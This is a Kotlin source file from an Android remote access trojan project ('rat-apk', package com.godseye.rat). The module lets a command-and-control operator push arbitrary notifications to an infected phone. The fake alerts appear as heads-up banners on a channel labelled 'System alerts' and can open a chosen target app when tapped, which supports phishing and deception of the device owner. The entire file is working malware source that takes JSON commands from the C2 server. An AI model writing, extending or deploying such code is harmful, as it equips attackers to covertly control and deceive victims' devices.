// language: Kotlin, file: rat-apk/app/src/main/java/com/godseye/rat/NotifSender.kt
package com.godseye.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import org.json.JSONObject

/**
 * Sends arbitrary notifications on behalf of the C2 operator.
 *
 * C2 command:  { "cmd": "notif_send", "title": "...", "body": "...",
 *                "ticker": "...", "pkg": "com.target.app",
 *                "big_text": true }
 *
 * "pkg" — if non-empty and the package is installed, tapping the notification
 *          opens that app.  Empty → opens nothing.
 * "big_text" — when true, uses BigTextStyle so long bodies don't truncate.
 *
 * Uses its own channel (ID "ge_notif") at IMPORTANCE_HIGH so it shows as
 * a heads-up banner.  Can be cancelled with { "cmd": "notif_cancel" }.
 */
object NotifSender {

    private const val CHANNEL_ID   = "ge_notif"
    private const val CHANNEL_NAME = "Notifications"
    // Use a range that won't collide with the foreground service notif (0x6765)
    private const val NOTIF_ID_BASE = 0x6E00

    // Monotonically increasing so each send is a fresh notification
    private var counter = 0

    fun send(
        ctx       : Context,
        title     : String,
        body      : String,
        ticker    : String,
        pkgToOpen : String,
        bigText   : Boolean
    ): String {
        return try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE)
                     as NotificationManager

            ensureChannel(nm)

            val id = NOTIF_ID_BASE + (counter++ and 0xFF)   // cycle through 256 slots

            val tapIntent: PendingIntent? = buildTapIntent(ctx, pkgToOpen)

            val notif = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                Notification.Builder(ctx, CHANNEL_ID)
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .setContentTitle(title)
                    .setContentText(body)
                    .setTicker(ticker.ifEmpty { body })
                    .setAutoCancel(true)
                    .apply {
                        if (bigText) setStyle(Notification.BigTextStyle().bigText(body))
                        if (tapIntent != null) setContentIntent(tapIntent)
                    }
                    .build()
            } else {
                @Suppress("DEPRECATION")
                Notification.Builder(ctx)
                    .setSmallIcon(android.R.drawable.ic_dialog_info)
                    .setContentTitle(title)
                    .setContentText(body)
                    .setTicker(ticker.ifEmpty { body })
                    .setAutoCancel(true)
                    .apply {
                        if (bigText) setStyle(Notification.BigTextStyle().bigText(body))
                        if (tapIntent != null) setContentIntent(tapIntent)
                    }
                    .build()
            }

            nm.notify(id, notif)

            JSONObject()
                .put("type",   "notif_sent")
                .put("id",     id)
                .put("title",  title)
                .put("status", "ok")
                .toString()

        } catch (t: Throwable) {
            JSONObject()
                .put("type",  "notif_sent")
                .put("error", t.message ?: "unknown")
                .toString()
        }
    }

    fun cancel(ctx: Context) {
        try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.cancelAll()
        } catch (_: Throwable) {}
    }

    fun cancelAll(ctx: Context): String {
        return try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE)
                     as NotificationManager
            nm.cancelAll()
            JSONObject().put("type", "notif_cancelled").put("status", "ok").toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "notif_cancelled").put("error", t.message ?: "unknown").toString()
        }
    }

    // ── helpers ───────────────────────────────────────────────────────────

    private fun ensureChannel(nm: NotificationManager) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.O) return
        if (nm.getNotificationChannel(CHANNEL_ID) != null) return
        val ch = NotificationChannel(
            CHANNEL_ID,
            CHANNEL_NAME,
            NotificationManager.IMPORTANCE_HIGH          // heads-up banner
        ).apply {
            description = "System alerts"
            setShowBadge(true)
            lockscreenVisibility = Notification.VISIBILITY_PUBLIC
            enableVibration(true)
        }
        nm.createNotificationChannel(ch)
    }

    private fun buildTapIntent(ctx: Context, pkg: String): PendingIntent? {
        if (pkg.isBlank()) return null
        return try {
            val launchIntent = ctx.packageManager.getLaunchIntentForPackage(pkg)
                ?: return null
            launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            PendingIntent.getActivity(
                ctx,
                counter,
                launchIntent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
        } catch (_: Throwable) { null }
    }
}